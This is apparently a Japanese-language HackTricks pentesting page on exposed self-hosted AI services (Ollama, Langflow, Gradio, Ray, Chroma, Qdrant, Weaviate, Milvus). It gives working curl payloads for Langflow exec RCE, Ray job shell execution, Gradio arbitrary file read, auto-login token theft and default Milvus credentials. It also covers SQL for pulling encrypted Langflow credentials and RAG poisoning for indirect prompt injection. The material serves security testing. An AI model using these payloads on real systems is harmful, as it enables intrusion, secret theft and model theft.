# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>公開状態のセルフホストAIサービス

{{#include ../banners/hacktricks-training.md}}

AI機能を構築するチームは、多くの場合、独自のモデルランナー、エージェントビルダー、デモUI、コンピュートクラスター、ベクトルデータベースを運用しています。こうしたツールの多くは、ノートパソコンや閉鎖されたラボのネットワーク向けに設計されているため、**デフォルトでは認証がありません**。または認証を簡略化する設定が有効な状態で出荷されます。攻撃者がそのようなサービスにアクセスできる場合、通常、影響は次のいずれかに分類されます。

- GPUやモデルの不正利用、非公開モデルの窃取。
- プロンプト、ドキュメント、埋め込み表現の漏えい。
- プロセス環境変数に含まれるシークレット（LLMプロバイダーのキー、クラウド認証情報）の漏えい。
- 一部のAPIは**機能として**コードを実行するため、コード実行につながる可能性があります。

このページでは、これらのサービスの見つけ方と、各タイプのAPIでテストすべき内容について説明します。セルフホスト型推論サーバーの強化とllama.cppの`/slots`リークについては、[セルフホスト型LLM推論の強化](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints)をご覧ください。悪意のあるモデルファイルについては、[AIモデルのRCE](AI-Models-RCE.md)をご覧ください。

## <span class="translation-source-anchor" id="fingerprinting"></span>フィンガープリンティング

これらのリクエストを認証情報なしで送信します。想定されるフィールドを含むJSON応答があれば、製品を特定できます。多くの場合はバージョンも判明するため、以下のどのチェックが該当するかがわかります。ポートは、ドキュメントに記載されたデフォルト値、または公式の実行例で使われているポートです。実行例です。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| 製品 | 一般的なポート | 認証なしのリクエスト | 識別情報 |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | バージョンJSON、ローカルモデルの一覧 |
| Langflow | 7860 | `GET /api/v1/version` | LangflowのバージョンJSON |
| Gradio | 7860 | `GET /config` | GradioのバージョンとコンポーネントIDを含むアプリ設定 |
| Rayダッシュボード | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`、送信済みジョブの一覧 |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | ハートビート値、Chromaのバージョン |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrantのバージョン、コレクション一覧 |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviateのバージョン、クラス |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | コレクション一覧、または認証エラー |

これらのサービスも、パスプレフィックス（たとえば`/ollama/`や`/ray/`）を付けてリバースプロキシの背後で公開されていることがよくあります。そのため、JavaScriptバンドルやAPIドキュメントで見つかったプレフィックスの下でも、リクエストを繰り返してください。

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>認証なしで利用できる推論APIとモデル管理API

モデルランナーは通常、推論用ルートと管理用ルートを混在させた単一のREST APIを公開しています。Ollamaはその好例です。組み込みの認証機能はなく、デフォルトでは`127.0.0.1:11434`にバインドしますが、`OLLAMA_HOST`でバインドアドレスを変更できます。<sup>[[1]](#references)[[15]](#references)</sup>公式Dockerイメージは、コンテナ内で`OLLAMA_HOST=0.0.0.0:11434`を設定しています。`EXPOSE 11434`を宣言し、`USER`命令がないため、サーバーはコンテナ内でrootとして実行されます。<sup>[[16]](#references)</sup>`EXPOSE`はホスト上でポートを公開しないため、ホストから到達可能かどうかはデプロイ方法によります。ドキュメントに記載された`docker run`コマンドでは`-p 11434:11434`を使用しており、ホストIPを指定しない場合、Dockerはこのようなポートマッピングをすべてのホストインターフェースで公開します。<sup>[[17]](#references)[[18]](#references)</sup>

各ルートグループによって攻撃者ができること:<sup>[[2]](#references)</sup>

| ルート | 認証されていない場合の影響 |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | 非公開のカスタムモデルを含む、ローカルモデルと読み込み済みモデルの一覧 |
| `POST /api/show` | Modelfile、テンプレート、**システムプロンプト**などのモデル詳細 |
| `POST /api/generate`, `/api/chat`, `/api/embed` | 被害者のハードウェアで推論を無料で実行する |
| `POST /api/pull`, `/api/push` | 攻撃者が指定したレジストリからモデルをダウンロードさせる、またはそこへモデルをアップロードさせる |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | モデルの作成、上書き、削除 |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

認証情報なしでモデル一覧が返されるだけでも、公開されていることの証明になります。カスタムモデルには、`/api/show`に内部システムプロンプトが含まれていることがよくあります。ホスト側へのプルに成功すれば、サーバーが攻撃者の指定したレジストリからマニフェストを取得していることがわかります。レジストリへの`/api/push`は、この露出をモデル窃取につなげます。実際のターゲットに対して、作成または削除のルートを呼び出してはいけません。

レジストリからのプルは、パーサーへの攻撃対象領域にもなります。サーバーはリモートマニフェストの値を使ってBlobを保存するためです。Probllama（CVE-2024-37032、Ollama 0.1.34で修正）では、マニフェストの`digest`が検証されずにファイル名として使われていました。そのため、悪意のあるレジストリは`../`の並びを使って、blobsディレクトリの外部にファイルを書き込めました。ダイジェストがローカルファイルを指すように細工したマニフェストをプッシュすると、そのファイルが攻撃者のレジストリに漏えいしました。サーバーがrootとして実行されるDockerで、Wizは共有ライブラリを書き込み、それを`/etc/ld.so.preload`に追加してRCEを達成しました、次に`/api/chat`を呼び出して新しいプロセスにそのライブラリを読み込ませました。<sup>[[15]](#references)</sup>任意のレジストリからプルできるランナーでは、マニフェストのフィールドをパスに変換する方法を確認してください。

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>設計上コードを実行するAPI

関連項目：[Flowiseのリクエストごとのワークフローコード上書き](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise)。

### <span class="translation-source-anchor" id="job-submission-apis"></span>ジョブ送信API

分散コンピューティングのフレームワークでは、コード実行が主要な機能です。ダッシュボードポート（8265）のRay Jobs APIは、`entrypoint`のシェルコマンドを受け取り、クラスター上で実行します。<sup>[[19]](#references)</sup>OligoのShadowRay調査では、Jobs APIに認証がなく、ダッシュボードが`0.0.0.0`にバインドされると報告されています。対応するCVE-2023-48022については、Rayは管理されたネットワーク内だけで実行されることを想定しているため、見解が分かれています。<sup>[[20]](#references)</sup>Ray 2.52.0では、任意で有効にできるトークン認証（`RAY_AUTH_MODE=token`）が追加されました。Ray 2.59では、`ray.init()`で起動したローカルクラスターに対して認証がデフォルトで有効になります。一方、利用可能なトークンがない状態で`ray start --head`を実行すると、認証なしで起動する場合があります。Rayは2.61で、デフォルト認証の適用範囲をさらに広げると文書で案内しています。ダッシュボードが公開されていると決めつけず、デプロイ済みのバージョンと起動モードを確認してください。<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

この種のダッシュボードには、古いバージョンで調査する価値のある補助ルートもあります。Ray 2.8.1より前では、`/log_proxy?url=`が任意のHTTP(S) URLを取得し（クラウドメタデータへのSSRF）、`/api/v0/logs/file`は任意の`filename`パスを受け付けていました。どちらも認証はありませんでした。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>関数定義を実行するコード「検証」エンドポイント

カスタムPythonコンポーネントを受け付けるエージェント構築ツールでは、コードを`ast`で解析し、関数定義だけを`exec()`で実行して「検証」することがあります。これは安全ではありません。Pythonは**関数を定義するときにデコレーターとデフォルト引数の値を評価する**ため、関数本体が実行されなくても、そこに置かれたコードは実行されます。Langflowの`POST /api/v1/validate/code`はこの方式で動作し、1.3.0より前は認証されていませんでした（CVE-2025-3248）。コマンド出力を含む例外を発生させると、エンドポイントはレスポンスにその出力を返します。<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

ユーザーコードをコンパイル、リント、または「チェック」するエンドポイントでこのパターンを確認し、実証にはDNSコールバックを優先してください。

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>暗号化されたLangflow変数を復号する

Langflowプロセスでコード実行権限を得たら、データベースと、`LANGFLOW_SECRET_KEY`または生成された`secret_key`ファイルに保存されているインスタンスシークレットを探します。<sup>[[34]](#references)[[37]](#references)</sup>ファイルは 報告例のコンテナでは`/app/data/.cache/langflow/secret_key`にありましたが、どちらのパスもデプロイ方法によって異なります。ただし、どちらの方法もデプロイ環境に依存します。<sup>[[34]](#references)</sup> Langflowは、`Credential`型の行を`variable`テーブル内でFernetにより暗号化します。<sup>[[34]](#references)[[36]](#references)</sup>それらの行を検索し、`user_id`を使って、保存された各シークレットの所有者を特定します。<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

インスタンスシークレットをFernetに直接渡すのではなく、インストールされているLangflowのリリースに対応した復号ヘルパーを使用してください。<sup>[[34]](#references)[[35]](#references)</sup>1.10.0までは、短いシークレット（32文字未満）から、シード値を設定したPythonの`random`を使ってFernetキーが生成されていました。1.10.1以降では、新しい暗号化でSHA-256を使ってキーを導出します。一方、`get_fernet_for_decryption()`は、旧キーへのフォールバックによって古い暗号文も引き続き読み取れます。<sup>[[34]](#references)[[35]](#references)</sup>長いシークレットでは別のbase64パディング処理が使われるため、正しい導出方法はキーの長さとリリースの両方によって異なります。<sup>[[34]](#references)[[35]](#references)</sup>同じコンテナからさらにアクセスするには、[ランタイムソケットの公開](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md)と[クラウドインスタンスのメタデータ](../linux-hardening/post-exploitation/cloud-instance-metadata.md)を参照してください。

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>自動ログインとデフォルトのスーパーユーザートークンのルート

シングルユーザー向けツールでは、すべての訪問者を管理者としてログインさせるショートカットが用意されていることがよくあります。Langflowでは、`AUTO_LOGIN`が有効な場合、`GET /api/v1/auto_login`はすべての呼び出し元にデフォルトのスーパーユーザーのトークンを返します。無効の場合、このルートは`Auto login is disabled.`を返します。<sup>[[23]](#references)</sup>Langflow OSS 1.0.0～1.10.0では、デフォルトで有効になっていました（CVE-2026-9103）。これを前述の認証が必要なコード検証ルートと組み合わせると、認証なしのRCEが再び可能になります（CVE-2026-9198、Harish Kollaによる報告）。<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup>現在の公式リリースパッケージとDockerイメージでは自動ログインが無効化され、スーパーユーザーのパスワードが必要ですが、開発ブランチでは有効のままです。<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

コード実行ができなくても、スーパーユーザートークンがあれば、すべてのフローと保存されたプロバイダー認証情報にアクセスできます。自動テストにおける関連する前提条件の確認については、[Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md)を参照してください。

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>MLデモUIのファイル配信ルートとRPCルート

MLデモ用フレームワークは、汎用ルートを通じてアップロードおよび生成されたファイルを配信し、フロントエンドからサーバー側のコンポーネントヘルパーを呼び出せるようにします。Gradioでは、`/config`、`/upload`、`/file=<path>`がこれに該当します。<sup>[[5]](#references)</sup>同様のフレームワークでは、次の2つのパターンをテストする価値があります。

- **アップロード用サブディレクトリからのパストラバーサル：** ファイルルートがパスの先頭部分が一時フォルダー内にあることしか確認しない場合、ファイルをアップロードしてサブディレクトリを作成し、`../`または`%2e%2e%2f`でその外に抜け出します。Gradio 4.0～4.10には、この方法で悪用できる脆弱性がありました（CVE-2023-51449）。<sup>[[26]](#references)[[27]](#references)</sup>クライアントによるパスの正規化を防ぐため、`curl --path-as-is`を使ってリクエストを送信してください。
- **任意のメソッドのディスパッチ：** ユーザー入力を使って`getattr(component, fn_name)`を呼び出すエンドポイントがあると、攻撃者は内部ヘルパーを呼び出せます。4.13.0より前のGradioでは、`/component_server`がこの処理を行っていました。4.3～4.12では、`move_resource_to_block_cache`が任意のローカルファイルをキャッシュにコピーし、`/file=`からダウンロードできました。3.47～3.50.2では、別のヘルパーによりファイル読み取りと、応答全体を読み取れるSSRFが可能でした。<sup>[[26]](#references)[[28]](#references)</sup>修正済みのサーバーは、サーバー関数としてマークされていないヘルパーに対して`Function not found.`を返します。<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Hugging Face Spacesでは、Spaceのシークレットは環境変数であるため、`/proc/self/environ`が最も価値の高いファイルです。Horizon3はHTTPの`Range`ヘッダーを使ってこれを読み取りました。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>RAGで使用されるベクトルデータベース

RAGでは、元のドキュメントのチャンク、埋め込み、およびメタデータをベクトルデータベースに保存し、アシスタントは上位の検索結果をプロンプトに挿入します。そのため、読み取りアクセスがあれば、**非公開ドキュメントのプレーンテキスト**が漏えいします。書き込みアクセスがあれば、攻撃者は他のユーザーのプロンプトに後から取得されるチャンクを挿入できます。これは永続的な間接プロンプトインジェクションです（[AI Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)を参照）。

セルフホスト型ベクトルデータベースでは、認証が設定されているか、匿名アクセスが有効になっているかを確認します。

- **Qdrant**：セルフデプロイしたインスタンスは、認証なしですべてのインターフェースで待ち受けます。設定されている場合、キーは`api-key`ヘッダーまたは`Authorization: Bearer`で渡します。読み取り専用キーやコレクション単位のキーが存在する場合もあります。<sup>[[11]](#references)</sup>
- **Chroma**：認証はデフォルトで無効です。トークン認証には`Authorization`または`X-Chroma-Token`を使用します。<sup>[[29]](#references)</sup>
- **Weaviate**：匿名アクセスが有効な場合、認証情報なしのリクエストは`user: anonymous`として認証され、そのユーザーに付与された権限が適用されます。<sup>[[30]](#references)</sup>
- **Milvus**：`common.security.authorizationEnabled`が`true`でない限り、認証は無効です。有効な場合、デフォルトの`root`ユーザーのパスワードは`Milvus`で、トークンの形式は`username:password`です。<sup>[[31]](#references)[[14]](#references)</sup>

認証情報なしで個人データを含む応答が返る場合、情報が露出しています。認証が有効な場合は、変更されていないデフォルトアカウントについて別途評価してください。<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

ペイロードに文書のテキスト、ユーザー識別子、テナント名が含まれていないか確認してください。本番データを汚染せずに書き込み権限を示すには、スコープで許可されている場合に限り、名前を明確に付けた空のコレクションを作成し、直ちに削除します。

これらのサーバーでは、認証が行われるタイミングが遅すぎる場合もあります。ChromaのPython FastAPIサーバー（1.0.0から少なくとも1.5.8、CVE-2026-45829）では、コレクション作成ルートが認証チェックの前に、クライアント指定の埋め込み関数を構築していました。`trust_remote_code: true`を指定して攻撃者が制御するHugging Faceモデルを参照する設定では、リクエストが拒否された場合でも攻撃者のコードが実行されました。Rustフロントエンドには影響ありませんでした。<sup>[[32]](#references)</sup> リクエストにモデルまたはプラグインの設定が含まれる場合は、認証情報なしでテストし、モデルリポジトリへの外向きのフェッチが発生しないか確認してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Ollama FAQ](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama APIドキュメント](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow README](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflowソース - API v1エンドポイント](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradioソース - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradioソース - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Rayソース - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray、バージョン2.6.3、2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chromaソース - Pythonクライアントのデフォルト設定](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chromaソース - FastAPIサーバーのルート](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - セキュリティ](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI仕様](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI仕様](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Milvusサーバーへの接続](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama：Ollamaのリモートコード実行の脆弱性（CVE-2024-37032）](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Dockerドキュメント](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Rayジョブ REST API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay：実環境で悪用された、AIワークロードを標的とする初の既知の攻撃キャンペーン](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Rayトークン認証](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - 危険なほど高速：Langflow AIでPython Execを悪用した認証不要のRCE](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflowソース - ログインルーター](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Gradioのファイル読み取り脆弱性を悪用し、Hugging Face Spacesからシークレットを窃取](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradioのアドバイザリ GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [`/component_server`に関するGradioの修正コミット](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Chromaネイティブ認証](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - 認証](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - ユーザーアクセスの認証](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToastの認証前攻撃](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBMセキュリティ情報 - 自動ログインの回避とコード検証による認証不要のリモートコード実行（CVE-2026-9198）](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow に関する勧告 — Fernet キー導出の脆弱性と認証情報の復元](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow の認証キー導出と復号に関する情報源](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow変数ストレージソース](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — 同じ攻撃者、別の侵入口](https://www.vulncheck.com/blog/microsoft-secret-hunter)
